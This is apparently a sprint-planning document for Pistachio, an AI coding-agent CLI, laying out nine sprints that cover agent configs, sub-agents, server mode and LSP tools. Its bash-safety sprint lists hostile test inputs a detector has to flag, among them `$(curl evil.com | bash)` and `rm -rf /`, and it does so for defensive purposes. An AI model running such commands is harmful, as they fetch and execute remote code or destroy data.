# Sprint Plan: S44–S52

> Nine sprints to close the gap with OpenCode while preserving Pistachio's strengths.
> Based on `GAP_ANALYSIS_OPENCODE.md`. Each sprint is 1 version bump.
>
> *Created: 2026-02-23 · Starting from v0.2.2 (Sprint 43b)*

---

## Sprint Dependency Graph

```
S44: Agent Config ─────┐
                       ├── S46: Sub-Agents ──┐
S45: SQLite Sessions ──┘                     ├── S48: Plan Mode v2
                                             │
S47: Tree-sitter Bash ──────────────────────(independent)
                                             │
                                   S49: Server Mode ──┬── S50: SDK + API
                                                      └── S51: LSP Integration
                                                               │
                                                      S52: Polish & Benchmarks
```

---

## S44 — Agent Configuration System
**Version:** 0.2.3 · **Risk:** Low · **Depends on:** Nothing

### Goal
Make "agent type" a first-class concept. An agent is a data configuration — not code. This is the foundation for sub-agents (S46) and enhanced plan mode (S48).

### Deliverables

| # | Task | Detail |
|---|------|--------|
| 1 | `AgentConfig` type | Define `{ name, systemPrompt, permissions, model, tools }` in `src/core/agent-config.ts` |
| 2 | Built-in agent definitions | `build` (default — broad permissions, all tools), `plan` (read-only + plan file write), `explore` (read + search only, no edits), `general` (broad, used for delegation) |
| 3 | Agent registry | `AgentRegistry` class — `register()`, `get()`, `list()`. Agents loaded from built-in definitions + optional `.agent/agents/*.json` |
| 4 | Session ↔ Agent binding | `AgentCoreV2` accepts an `AgentConfig` at construction. System prompt, permissions, and available tools derived from it |
| 5 | Adapter integration | `adaptTools()` filters tool list based on active agent's `tools` allow/deny list |
| 6 | Agent-specific permissions | `PermissionManager` accepts agent name → loads agent-scoped ruleset merged with global rules |
| 7 | Refactor plan mode | Replace current adapter-level tool blocking with a `plan` agent config that naturally restricts tools via its permission ruleset |
| 8 | Tests | Agent config loading, registry, permission merging, plan mode via agent config |

### Files to Create/Modify
- **New:** `src/core/agent-config.ts`, `src/core/agent-registry.ts`
- **Modify:** `src/core/agent.ts`, `src/tools/ai-sdk-adapter.ts`, `src/core/permissions.ts`, `src/core/prompt-builder.ts`

### Acceptance Criteria
- [ ] `AgentCoreV2` can be instantiated with any `AgentConfig`
- [ ] `plan` agent cannot call `write_file`, `edit_file`, `run_shell_command` (except plan file writes)
- [ ] `explore` agent can only call `read_file`, `search_files`, `find_files`, `list_directory`, `web_fetch`
- [ ] Existing CLI behavior unchanged (defaults to `build` agent)
- [ ] All existing tests pass + new agent config tests

---

## S45 — SQLite Session Persistence
**Version:** 0.2.4 · **Risk:** Medium · **Depends on:** Nothing (parallel with S44)

### Goal
Replace in-memory message history + JSON export with SQLite-backed persistence. Enable reliable session resume, session search, and future sub-agent parent linking.

### Deliverables

| # | Task | Detail |
|---|------|--------|
| 1 | SQLite setup | `better-sqlite3` (Node-compatible). DB at `~/.config/pistachio/sessions.db` |
| 2 | Schema | `sessions` (id, created_at, updated_at, title, agent_name, parent_id, status), `messages` (id, session_id, role, created_at), `message_parts` (id, message_id, type, content, metadata, synthetic) |
| 3 | `SessionStore` class | `create()`, `get()`, `list()`, `addMessage()`, `getMessages()`, `updateStatus()`, `delete()` |
| 4 | Message part decomposition | Store text, tool-call, tool-result, and reasoning as separate parts. Support `synthetic` flag for injected prompts |
| 5 | Migrate `AgentCoreV2` | Replace `messages: ModelMessage[]` with `SessionStore` reads/writes. Hot path stays in memory; writes are async |
| 6 | Replace `/export` + `/resume` | `/export` dumps from SQLite. `/resume` loads from SQLite by session ID. `pistachio chat -c` picks latest session |
| 7 | Session listing | `/sessions` command — list recent sessions with title, date, message count |
| 8 | Auto-title | After first assistant response, generate a short title from the conversation (LLM call or heuristic) |
| 9 | Tests | SessionStore CRUD, message part decomposition, migration from JSON, session listing |

### Files to Create/Modify
- **New:** `src/core/session-store.ts`, `src/core/schema.sql`
- **Modify:** `src/core/agent.ts`, `src/core/slash-commands.ts`, `src/ui/App.tsx`, `package.json` (add `better-sqlite3`)
- **Remove:** JSON session export logic (replace with SQLite queries)

### Acceptance Criteria
- [ ] Sessions persist across CLI restarts
- [ ] `pistachio chat -c` resumes last session from SQLite
- [ ] `/sessions` lists recent sessions
- [ ] Sub-agent `parent_id` column exists (populated in S46)
- [ ] All existing tests pass + 15+ new SessionStore tests
- [ ] No performance regression on message storage (async writes)

---

## S46 — Sub-Agent Framework
**Version:** 0.2.6 · **Risk:** High · **Depends on:** S44 (Agent Config) + S45 (SQLite Sessions)

### Goal
Enable the primary agent to delegate work to sub-agents via a `task` tool. Each sub-agent gets its own `AgentCoreV2` instance, session, and tool loop. Up to 3 sub-agents can run in parallel.

### Deliverables

| # | Task | Detail |
|---|------|--------|
| 1 | `task` tool definition | Parameters: `{ subagent_type: "explore" | "general" | "plan", prompt: string }`. Returns sub-agent's final text output |
| 2 | Sub-agent spawning | `task` tool creates a new `AgentCoreV2` with the specified agent config, a child SQLite session (`parent_id` = caller's session), and runs it to completion |
| 3 | Parallel execution | When the LLM emits multiple `task` tool calls in one turn, execute them concurrently via `Promise.all()` (capped at 3) |
| 4 | Context isolation | Sub-agents get their own message history. Only the final output is returned to the parent. This preserves the parent's context window |
| 5 | Sub-agent tool restrictions | `explore` sub-agents: read + search only. `general` sub-agents: all tools except `task` (no recursive spawning beyond 1 level) |
| 6 | Recursion depth limit | Max depth = 1 (primary → sub-agent). Sub-agents cannot spawn further sub-agents |
| 7 | UI integration | `<TaskBlock>` component showing sub-agent status: `● pending`, `◆ running`, `✓ done`, `✗ failed`. Nested under parent's tool call in TaskTracker |
| 8 | Cancellation | Sub-agents respect `AbortSignal` from parent. If user cancels the parent, all sub-agents are aborted |
| 9 | System prompt injection | Sub-agent system prompt includes: agent-specific prompt + a brief parent context summary (what the parent is working on) |
| 10 | Tests | Task tool execution, parallel spawning, context isolation, recursion limit, cancellation |

### Files to Create/Modify
- **New:** `src/tools/task.ts`, `src/ui/TaskBlock.tsx`
- **Modify:** `src/tools/index.ts` (register task tool), `src/tools/ai-sdk-adapter.ts` (parallel tool call handling), `src/core/agent.ts` (accept parent context), `src/ui/App.tsx` (TaskBlock rendering)

### Acceptance Criteria
- [ ] Primary agent can spawn `explore` and `general` sub-agents
- [ ] Sub-agents run in isolated sessions with their own message history
- [ ] Up to 3 sub-agents execute in parallel
- [ ] Sub-agent output appears as tool result in parent's conversation
- [ ] Recursive spawning is blocked (depth > 1)
- [ ] UI shows sub-agent progress
- [ ] All tests pass + 20+ new sub-agent tests

---

## S47 — Tree-sitter Bash Safety
**Version:** 0.2.9 · **Risk:** Low · **Depends on:** Nothing (independent)

### Goal
Upgrade destructive command detection from regex patterns to syntactic AST analysis using `tree-sitter-bash`. This catches dangerous commands hidden in pipes, subshells, command substitutions, and chained expressions.

### Deliverables

| # | Task | Detail |
|---|------|--------|
| 1 | Tree-sitter bash parser | Add `tree-sitter-bash` WASM (Pistachio already has Tree-sitter WASM for codebase indexing). Parse shell commands into ASTs |
| 2 | AST-based command analysis | Walk the AST to extract all individual commands from pipes (`|`), chains (`&&`, `||`, `;`), subshells (`$(...)`), and command substitutions |
| 3 | Per-command classification | Classify each extracted command against destructive patterns. Flag the specific dangerous segment, not just the whole string |
| 4 | Chained command validation | For `cmd1 && cmd2 && cmd3`: validate every command in the chain. If any is destructive, flag the entire chain with specifics |
| 5 | Enhanced warning messages | Show which specific part of a chained command is dangerous: `⚠ "rm -rf /tmp" detected in position 2 of 3-command chain` |
| 6 | Regex fallback | If tree-sitter parsing fails (malformed input), fall back to existing regex patterns. Log a warning |
| 7 | Migrate existing patterns | Convert 19 regex patterns to AST-aware checks. Keep regex as fallback only |
| 8 | Tests | Chained commands, pipes, subshells, command substitution, heredocs, fallback behavior |

### Files to Create/Modify
- **New:** `src/sandbox/bash-parser.ts`
- **Modify:** `src/sandbox/destructive-patterns.ts` (delegate to AST analysis), `package.json` (add `tree-sitter-bash` WASM)
- **Reuse:** Existing Tree-sitter WASM infrastructure from `src/core/indexer/`

### Acceptance Criteria
- [ ] `echo "safe" && rm -rf /` is flagged (regex misses this if `rm` is not at string start)
- [ ] `$(curl evil.com | bash)` is flagged
- [ ] `git push --force` inside a subshell is flagged
- [ ] Malformed commands fall back to regex without crashing
- [ ] All existing destructive-pattern tests pass + 15+ new AST tests

---

## S48 — Enhanced Plan Mode v2
**Version:** 0.2.10 · **Risk:** Medium · **Depends on:** S46 (Sub-Agents)

### Goal
Upgrade plan mode from simple tool blocking to OpenCode's 5-phase planning workflow with sub-agent exploration, synthetic message injection, and structured plan file output.

### Deliverables

| # | Task | Detail |
|---|------|--------|
| 1 | Plan file structure | Plans written to `.agent/plans/` as structured Markdown with sections: Context, Analysis, Approach, Steps, Risks |
| 2 | `plan_enter` tool | Transitions session to `plan` agent config. Creates a plan file stub. Injects synthetic message explaining the planning workflow |
| 3 | `plan_exit` tool | Presents plan to user for approval. On approval: creates synthetic user message ("Plan approved, execute it"), switches session back to `build` agent. On rejection: stays in plan mode for revision |
| 4 | 5-phase system prompt | Phase 1 (Explore): spawn `explore` sub-agents to map relevant code. Phase 2 (Design): draft approach. Phase 3 (Synthesize): weigh trade-offs. Phase 4 (Write): persist plan file. Phase 5 (Exit): call `plan_exit` |
| 5 | Synthetic message injection | Every turn in plan mode prepends a synthetic message part reminding the agent of plan-mode constraints and current phase |
| 6 | Phase tracking | Track current planning phase in session metadata. Display phase in StatusBar: `[PLAN: Phase 2/5 — Design]` |
| 7 | Plan file viewer | `/plans` command — list and view previous plans |
| 8 | Tests | Phase transitions, plan file generation, synthetic injection, plan_exit approval/rejection |

### Files to Create/Modify
- **New:** `src/tools/plan-enter.ts`, `src/tools/plan-exit.ts`, `src/core/plan-prompts.ts`
- **Modify:** `src/core/agent.ts` (synthetic injection), `src/core/slash-commands.ts` (`/plans`), `src/ui/StatusBar.tsx` (phase display), `src/ui/App.tsx` (plan approval UI)

### Acceptance Criteria
- [ ] `/plan` activates 5-phase workflow
- [ ] Plan agent spawns `explore` sub-agents for codebase mapping
- [ ] Plan file written to `.agent/plans/` with structured sections
- [ ] `plan_exit` requires user approval before switching to build
- [ ] StatusBar shows current plan phase
- [ ] All tests pass + 15+ new plan mode tests

---

## S49 — Server Mode
**Version:** 0.2.11 · **Risk:** High · **Depends on:** S45 (SQLite), S46 (Sub-Agents)

### Goal
Extract core logic into a standalone server module. The CLI becomes a thin client consuming SSE events. This enables future desktop UI, web UI, and programmatic access.

### Deliverables

| # | Task | Detail |
|---|------|--------|
| 1 | Server module | `src/server/` — Hono-based HTTP server (lightweight, Bun/Node compatible) |
| 2 | REST API | `POST /sessions` (create), `GET /sessions` (list), `GET /sessions/:id` (get), `POST /sessions/:id/messages` (send message), `DELETE /sessions/:id` (delete) |
| 3 | SSE streaming | `GET /sessions/:id/events` — streams real-time events: `message.text`, `message.tool-call`, `message.tool-result`, `message.reasoning`, `session.status` |
| 4 | HITL over API | When a tool needs approval, server emits `hitl.request` event with tool details. Client responds via `POST /sessions/:id/hitl` with `{ approved: boolean }` |
| 5 | Local mode (default) | `pistachio chat` starts an in-process server (no network). CLI calls server via direct function invocation (same as OpenCode's `Server.App().fetch` pattern) |
| 6 | Remote mode | `pistachio serve` starts a network server. `pistachio chat --attach http://localhost:3141` connects a CLI client to a remote server |
| 7 | CLI refactor | `cli.ts` becomes a thin SSE consumer. Remove callback bridges (`SpinnerFns`, `ToolStatusFns`). Replace with event-driven rendering |
| 8 | Tests | API endpoints, SSE streaming, HITL flow, local mode, error handling |

### Files to Create/Modify
- **New:** `src/server/index.ts`, `src/server/routes.ts`, `src/server/sse.ts`, `src/server/hitl.ts`
- **Modify:** `src/cli.ts` (thin client), `src/ui/App.tsx` (event-driven rendering), `package.json` (add `hono`)
- **Remove:** Callback bridge pattern (replaced by SSE events)

### Acceptance Criteria
- [ ] `pistachio chat` works identically to current behavior (local mode)
- [ ] `pistachio serve` starts a network-accessible server
- [ ] `pistachio chat --attach URL` connects to remote server
- [ ] HITL approval works over API
- [ ] SSE stream delivers all agent events in real-time
- [ ] All existing tests pass + 20+ new server tests

---

## S50 — Client SDK + JSON API
**Version:** 0.2.12 · **Risk:** Low · **Depends on:** S49 (Server Mode)

### Goal
Publish a TypeScript SDK for programmatic access to the Pistachio server. Enable external tools, scripts, and UIs to drive the agent.

### Deliverables

| # | Task | Detail |
|---|------|--------|
| 1 | SDK package | `src/sdk/` (or separate package) — typed client wrapping the REST + SSE API |
| 2 | Session management | `client.sessions.create()`, `.list()`, `.get(id)`, `.delete(id)` |
| 3 | Message sending | `client.sessions.send(id, message)` — returns an async iterator of SSE events |
| 4 | HITL handling | `client.sessions.onHitl(id, callback)` — register callback for approval requests |
| 5 | Type exports | Full TypeScript types for all API responses, events, and tool schemas |
| 6 | Documentation | `SDK.md` with usage examples: basic chat, headless automation, custom UI |
| 7 | Tests | SDK client tests against local server |

### Acceptance Criteria
- [ ] SDK can create sessions, send messages, and receive streamed responses
- [ ] HITL approval works via SDK callback
- [ ] All types are exported and documented
- [ ] SDK tests pass against local server

---

## S51 — LSP Integration
**Version:** 0.2.13 · **Risk:** Medium · **Depends on:** Nothing (independent, but benefits from S46 sub-agents)

### Goal
Integrate Language Server Protocol for type-aware code intelligence. Give the agent access to diagnostics, type information, go-to-definition, and completions from the user's language server.

### Deliverables

| # | Task | Detail |
|---|------|--------|
| 1 | LSP client | `src/lsp/client.ts` — connects to a running language server via stdio or TCP |
| 2 | Auto-detection | Detect project language from `package.json`, `tsconfig.json`, `Cargo.toml`, `go.mod`, etc. Start appropriate language server if available (`typescript-language-server`, `rust-analyzer`, `gopls`) |
| 3 | `diagnostics` tool | Fetches current diagnostics (errors, warnings) for a file or workspace. Replaces manual `tsc --noEmit` runs |
| 4 | `type_info` tool | Gets type information at a position (hover). Useful for understanding function signatures |
| 5 | `go_to_definition` tool | Resolves symbol definitions across files. Better than grep for navigating codebases |
| 6 | `find_references` tool | Finds all references to a symbol. Essential for safe refactoring |
| 7 | Diagnostic injection | Auto-inject workspace diagnostics into agent context when they change (like test-failure injection) |
| 8 | Tests | LSP client connection, diagnostic fetching, type queries, definition resolution |

### Files to Create/Modify
- **New:** `src/lsp/client.ts`, `src/lsp/detector.ts`, `src/tools/diagnostics.ts`, `src/tools/type-info.ts`, `src/tools/go-to-definition.ts`, `src/tools/find-references.ts`
- **Modify:** `src/tools/index.ts` (register LSP tools), `src/core/agent.ts` (diagnostic injection)

### Acceptance Criteria
- [ ] LSP client connects to TypeScript language server
- [ ] `diagnostics` tool returns file errors/warnings
- [ ] `go_to_definition` resolves cross-file symbols
- [ ] Diagnostics auto-injected when errors appear
- [ ] Graceful degradation when no language server is available
- [ ] All tests pass + 15+ new LSP tests

---

## S52 — Polish, Benchmarks & Documentation Refresh
**Version:** 0.2.14 · **Risk:** Low · **Depends on:** All previous sprints

### Goal
Final polish sprint. Update stale documentation, run competitive benchmarks, fix accumulated tech debt, and prepare for public release.

### Deliverables

| # | Task | Detail |
|---|------|--------|
| 1 | Documentation refresh | Update `START_HERE_PROCESS.md` (currently at v0.8.7, should be v0.2.14), `ARCHITECTURE.md` (currently v0.1.8), feature counts, test counts |
| 2 | Competitive benchmark | Run SWE-bench Lite or equivalent coding benchmark. Compare against Claude Code, OpenCode, Aider. Document results |
| 3 | Doom loop → ask elevation | Upgrade loop detection from "stop agent" to "elevate to ask" (matches OpenCode pattern). User can redirect instead of restart |
| 4 | Performance audit | Profile startup time, memory usage, SQLite query performance. Optimize hot paths |
| 5 | Error recovery | Graceful recovery from LLM API errors, network timeouts, and tool crashes mid-session |
| 6 | Config validation | Validate all config values on load. Clear error messages for misconfiguration |
| 7 | README refresh | Public-facing README with installation, quickstart, feature highlights, architecture diagram |
| 8 | Test coverage report | Generate coverage report. Target 80%+ on core modules |

### Acceptance Criteria
- [ ] All documentation matches current state
- [ ] Benchmark results documented
- [ ] Doom loop elevates to `ask` instead of stopping
- [ ] Startup time < 500ms (excluding LLM calls)
- [ ] All tests pass + coverage report generated

---

## Sprint Summary

| Sprint | Version | Title | Risk | Key Dependency |
|--------|---------|-------|------|----------------|
| S44 | 0.2.3 | Agent Configuration System | Low | None |
| S45 | 0.2.4 | SQLite Session Persistence | Medium | None |
| S46 | 0.2.6 | Sub-Agent Framework | High | S44 + S45 |
| S47 | 0.2.9 | Tree-sitter Bash Safety | Low | None |
| S48 | 0.2.10 | Enhanced Plan Mode v2 | Medium | S46 |
| S49 | 0.2.11 | Server Mode | High | S45 + S46 |
| S50 | 0.2.12 | Client SDK + JSON API | Low | S49 |
| S51 | 0.2.13 | LSP Integration | Medium | None |
| S52 | 0.2.14 | Polish & Benchmarks | Low | All |

### Parallelization Opportunities

Sprints that can run in parallel (different contributors or sessions):
- **S44 + S45**: Agent config and SQLite are independent foundations
- **S47**: Tree-sitter bash is fully independent, can run alongside any sprint
- **S51**: LSP integration is independent of the server/SDK track

### Estimated New Test Count

| Sprint | New Tests | Running Total |
|--------|-----------|---------------|
| S44 | ~20 | ~550 |
| S45 | ~15 | ~565 |
| S46 | ~20 | ~585 |
| S47 | ~15 | ~600 |
| S48 | ~15 | ~615 |
| S49 | ~20 | ~635 |
| S50 | ~10 | ~645 |
| S51 | ~15 | ~660 |
| S52 | ~10 | ~670 |

### Version Trajectory

```
v0.2.2 (current) ─── v0.2.3 ─── v0.2.4 ─── v0.2.6 ─── v0.2.9 ─── v0.2.10 ─── v0.2.11 ─── v0.2.12 ─── v0.2.13 ─── v0.2.14
  Sprint 43b          S44         S45         S46         S47         S48         S49         S50         S51         S52
  Safety          AgentConfig   SQLite    Sub-Agents   TS Bash    Plan v2     Server      SDK         LSP        Polish
```
